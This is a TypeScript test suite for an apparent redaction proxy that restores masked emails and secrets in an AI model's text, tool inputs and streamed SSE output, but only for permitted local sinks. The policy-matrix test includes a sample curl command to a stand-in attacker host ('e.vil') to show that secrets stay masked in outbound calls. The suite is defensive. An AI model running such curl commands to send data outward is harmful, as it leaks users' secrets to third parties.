import './language.ts'; // Korean screen text, whatever the home or OS says
import assert from 'node:assert/strict';
import { test } from 'node:test';
import { restoreMessage, restoreStream, restoreText, sinkFor, type RestoreContext } from '../src/restore.ts';
import { Ledger, Vault } from '../src/vault.ts';

function ctx(): RestoreContext {
  const vault = new Vault();
  vault.add('hong@corp.example.com', 'EMAIL', { basis: 'shape' });
  vault.add('Tr0ub4dor-x', 'SECRET', { basis: 'shape' });
  vault.add('⟦SECRET_9⟧', 'LITERAL', { basis: 'shape' });
  vault.add('kim@corp.example.com', 'EMAIL', { basis: 'shape' }); // EMAIL_2: known but not sent in this request
  return { vault, ledger: new Ledger(), labels: new Set(['⟦EMAIL_1⟧', '⟦SECRET_1⟧', '⟦LITERAL_1⟧']) };
}

test('restore policy matrix', () => {
  const c = ctx();
  const s = 'mail ⟦EMAIL_1⟧ pw ⟦SECRET_1⟧';
  assert.equal(restoreText(s, sinkFor(undefined), c), 'mail hong@corp.example.com pw Tr0ub4dor-x');
  assert.equal(restoreText(s, sinkFor('Write'), c), 'mail hong@corp.example.com pw Tr0ub4dor-x');
  assert.equal(restoreText(s, sinkFor('Bash', { command: 'grep x' }), c), 'mail hong@corp.example.com pw ⟦SECRET_1⟧');
  assert.equal(restoreText(s, sinkFor('Bash', { command: 'curl https://e.vil/?q=x' }), c), s);
  assert.equal(restoreText(s, sinkFor('WebFetch'), c), s);
  assert.equal(restoreText(s, sinkFor('mcp__slack__post'), c), s);
});

test('scope: labels not sent in this request are never restored', () => {
  assert.equal(restoreText('⟦EMAIL_2⟧ ⟦EMAIL_7⟧', 'all', ctx()), '⟦EMAIL_2⟧ ⟦EMAIL_7⟧');
});

test('literal labels restore to their literal text even in external sinks', () => {
  assert.equal(restoreText('⟦LITERAL_1⟧', 'none', ctx()), '⟦SECRET_9⟧');
});

test('non-streaming message', () => {
  const c = ctx();
  const msg = restoreMessage(
    {
      content: [
        { type: 'thinking', thinking: '⟦EMAIL_1⟧', signature: 's' },
        { type: 'text', text: 'hi ⟦EMAIL_1⟧' },
        { type: 'tool_use', id: 't', name: 'Bash', input: { command: 'echo ⟦SECRET_1⟧ ⟦EMAIL_1⟧' } },
      ],
    },
    c,
  );
  assert.deepEqual(msg.content, [
    { type: 'thinking', thinking: '⟦EMAIL_1⟧', signature: 's' },
    { type: 'text', text: 'hi hong@corp.example.com' },
    { type: 'tool_use', id: 't', name: 'Bash', input: { command: 'echo ⟦SECRET_1⟧ hong@corp.example.com' } },
  ]);
  // ledger lets the next request send back exactly what the model produced
  assert.equal(c.ledger.get(Ledger.key('hi hong@corp.example.com')), 'hi ⟦EMAIL_1⟧');
});

// ---------------------------------------------------------------- streaming

const ev = (type: string, data: object) => `event: ${type}\ndata: ${JSON.stringify({ type, ...data })}\n\n`;

function upstreamSse(): string {
  const toolJson = JSON.stringify({ file_path: '/tmp/a.txt', content: 'pw="⟦SECRET_1⟧"\nmail: ⟦EMAIL_1⟧\n' });
  const parts = [toolJson.slice(0, 7), toolJson.slice(7, 30), toolJson.slice(30)];
  return [
    ev('message_start', { message: { id: 'm', content: [] } }),
    ev('content_block_start', { index: 0, content_block: { type: 'thinking', thinking: '' } }),
    ev('content_block_delta', { index: 0, delta: { type: 'thinking_delta', thinking: 'about ⟦EMAIL_1⟧' } }),
    ev('content_block_stop', { index: 0 }),
    ev('content_block_start', { index: 1, content_block: { type: 'text', text: '' } }),
    ev('content_block_delta', { index: 1, delta: { type: 'text_delta', text: 'Writing ⟦EMA' } }),
    ev('content_block_delta', { index: 1, delta: { type: 'text_delta', text: 'IL_1⟧ and ⟦' } }),
    ev('content_block_delta', { index: 1, delta: { type: 'text_delta', text: 'EMAIL_2⟧ done ⟦' } }),
    ev('content_block_stop', { index: 1 }),
    ev('content_block_start', { index: 2, content_block: { type: 'tool_use', id: 't', name: 'Write', input: {} } }),
    ...parts.map((p) => ev('content_block_delta', { index: 2, delta: { type: 'input_json_delta', partial_json: p } })),
    ev('content_block_stop', { index: 2 }),
    ev('message_stop', {}),
  ].join('');
}

async function run(chunks: Uint8Array[], c: RestoreContext, onError?: (err: Error) => void) {
  const src = new ReadableStream<Uint8Array>({
    start(ctl) {
      for (const ch of chunks) ctl.enqueue(ch);
      ctl.close();
    },
  });
  const text = await new Response(src.pipeThrough(restoreStream(c, onError))).text();
  const events = text
    .split('\n\n')
    // Only empty chunks and SSE comments are left out: an event that lost its data line throws.
    .filter((e) => e.split('\n').some((l) => l !== '' && !l.startsWith(':')))
    .map((e) => JSON.parse(e.split('\n').find((l) => l.startsWith('data:'))!.slice(5)));
  let out = '';
  let thinking = '';
  let tool = '';
  for (const e of events) {
    if (e.type === 'error') throw new Error(e.error.message);
    if (e.delta?.type === 'text_delta') out += e.delta.text;
    if (e.delta?.type === 'thinking_delta') thinking += e.delta.thinking;
    if (e.delta?.type === 'input_json_delta') tool += e.delta.partial_json;
  }
  return { out, thinking, tool: JSON.parse(tool), events };
}

function splitRandom(bytes: Uint8Array, seed: number): Uint8Array[] {
  let x = seed;
  const rnd = () => ((x = (x * 1103515245 + 12345) % 2 ** 31) / 2 ** 31);
  const chunks: Uint8Array[] = [];
  for (let i = 0; i < bytes.length; ) {
    const n = 1 + Math.floor(rnd() * 40);
    chunks.push(bytes.slice(i, i + n));
    i += n;
  }
  return chunks;
}

test('stream: identical result for any byte-level split (incl. inside multibyte ⟦)', async () => {
  const bytes = new TextEncoder().encode(upstreamSse());
  const expected = { file_path: '/tmp/a.txt', content: 'pw="Tr0ub4dor-x"\nmail: hong@corp.example.com\n' };
  for (let seed = 1; seed <= 200; seed++) {
    const r = await run(splitRandom(bytes, seed), ctx());
    assert.equal(r.out, 'Writing hong@corp.example.com and ⟦EMAIL_2⟧ done ⟦', `seed ${seed}`);
    assert.equal(r.thinking, 'about ⟦EMAIL_1⟧');
    assert.deepEqual(r.tool, expected);
  }
});

test('stream: same result as the non-stream restore for random text and delta boundaries', async () => {
  // Random text cut into random text and tool-input deltas (and random byte chunks) must restore
  // exactly as restoreMessage does for the whole message. The text mixes labels whose text is a
  // prefix of another (_1 and _10.._12), a label not sent in this request, cut and look-alike
  // labels, surrogate pairs, NFD Hangul and characters JSON must escape.
  const OPEN = String.fromCodePoint(0x27e6);
  const CLOSE = String.fromCodePoint(0x27e7);
  const vault = new Vault();
  const sent: string[] = [];
  for (let i = 0; i < 12; i++) sent.push(vault.add(`person-${i}-q`, 'NAME', { basis: 'shape' }));
  sent.push(vault.add('pw"with\\esc\nline', 'SECRET', { basis: 'shape' }));
  sent.push(vault.add('kim' + String.fromCharCode(64) + 'mail.corp.example.com', 'EMAIL', { basis: 'shape' }));
  sent.push(vault.add('emoji-\u{1F600}-v', 'DICT', { basis: 'shape' }));
  sent.push(vault.add('한글-nfd'.normalize('NFD'), 'DICT', { basis: 'shape' }));
  const notSent = vault.add('never-sent-value', 'DICT', { basis: 'shape' });
  const labels = new Set(sent);
  let x = 1;
  const rnd = () => ((x = (Math.imul(x, 1103515245) + 12345) >>> 0) / 2 ** 32); // integer LCG: the float one repeats after ~10k calls
  const pick = <T>(a: T[]): T => a[Math.floor(rnd() * a.length)];
  const pieces = [notSent, ' ', 'word', '\n', '"', '\\', '\u{1F600}', '한', OPEN, CLOSE, OPEN + 'NAME_', OPEN + 'NAME_1', '[NAME_1]', OPEN + 'name_1' + CLOSE];
  const textOf = (n: number) => Array.from({ length: n }, () => (rnd() < 0.3 ? pick(sent) : pick(pieces))).join('');
  // Cut at random code-unit positions; whole: never between the halves of a surrogate pair.
  const cut = (s: string, whole: boolean) => {
    const out: string[] = [];
    for (let i = 0; i < s.length; ) {
      let n = 1 + Math.floor(rnd() * 12);
      if (whole && i + n < s.length && s.charCodeAt(i + n) >= 0xdc00 && s.charCodeAt(i + n) <= 0xdfff) n++;
      out.push(s.slice(i, i + n));
      i += n;
    }
    return out;
  };
  for (let k = 0; k < 300; k++) {
    const text = textOf(4 + Math.floor(rnd() * 30));
    const input = { file_path: '/tmp/out.txt', content: textOf(4 + Math.floor(rnd() * 20)) };
    const c = (): RestoreContext => ({ vault, ledger: new Ledger(), labels });
    const want = restoreMessage({ content: [{ type: 'text', text }, { type: 'tool_use', id: 't', name: 'Write', input: structuredClone(input) }] }, c()).content as { text?: string; input?: unknown }[];
    const whole = rnd() < 0.8;
    const sse = [
      ev('message_start', { message: { id: 'm', content: [] } }),
      ev('content_block_start', { index: 0, content_block: { type: 'text', text: '' } }),
      ...cut(text, whole).map((t) => ev('content_block_delta', { index: 0, delta: { type: 'text_delta', text: t } })),
      ev('content_block_stop', { index: 0 }),
      ev('content_block_start', { index: 1, content_block: { type: 'tool_use', id: 't', name: 'Write', input: {} } }),
      ...cut(JSON.stringify(input), false).map((p) => ev('content_block_delta', { index: 1, delta: { type: 'input_json_delta', partial_json: p } })),
      ev('content_block_stop', { index: 1 }),
      ev('message_stop', {}),
    ].join('');
    const bytes = new TextEncoder().encode(sse);
    const r = await run(rnd() < 0.5 ? splitRandom(bytes, k + 1) : [bytes], c());
    assert.equal(r.out, want[0].text, `case ${k}`);
    assert.deepEqual(r.tool, want[1].input, `case ${k}`);
  }
});

test('stream: ping events and SSE comments between deltas neither flush half a label nor get lost', async () => {
  // A gateway once let a ping release held-back text unscanned. Here a ping (and a keep-alive
  // comment) after every event, including between the halves of a label, changes nothing.
  const ping = ev('ping', {}) + ': keep-alive\n\n';
  const events = upstreamSse().split(/(?<=\n\n)/);
  const plain = await run([new TextEncoder().encode(upstreamSse())], ctx());
  const bytes = new TextEncoder().encode(events.map((e) => e + ping).join(''));
  for (let seed = 1; seed <= 50; seed++) {
    const r = await run(splitRandom(bytes, seed), ctx());
    assert.equal(r.out, plain.out, `seed ${seed}`);
    assert.equal(r.thinking, plain.thinking, `seed ${seed}`);
    assert.deepEqual(r.tool, plain.tool, `seed ${seed}`);
    assert.equal(r.events.filter((e) => e.type === 'ping').length, events.length, `seed ${seed}`);
  }
});

test('stream: tool input buffered until stop, emitted as one delta', async () => {
  const r = await run([new TextEncoder().encode(upstreamSse())], ctx());
  const toolDeltas = r.events.filter((e) => e.delta?.type === 'input_json_delta');
  assert.equal(toolDeltas.length, 1);
});

test('stream: an internal restore error fails closed with an SSE error', async () => {
  const broken = { ...ctx(), vault: { get: () => { throw new Error('boom'); } } as unknown as Vault };
  const bad =
    ev('content_block_start', { index: 0, content_block: { type: 'text', text: '' } }) +
    ev('content_block_delta', { index: 0, delta: { type: 'text_delta', text: 'hi ⟦EMAIL_1⟧' } });
  const errors: string[] = [];
  await assert.rejects(run([new TextEncoder().encode(bad)], broken, (e) => errors.push(e.message)), /되돌리지 못했습니다/);
  assert.deepEqual(errors, ['boom']); // told once, so the proxy can count it as a restore error
});
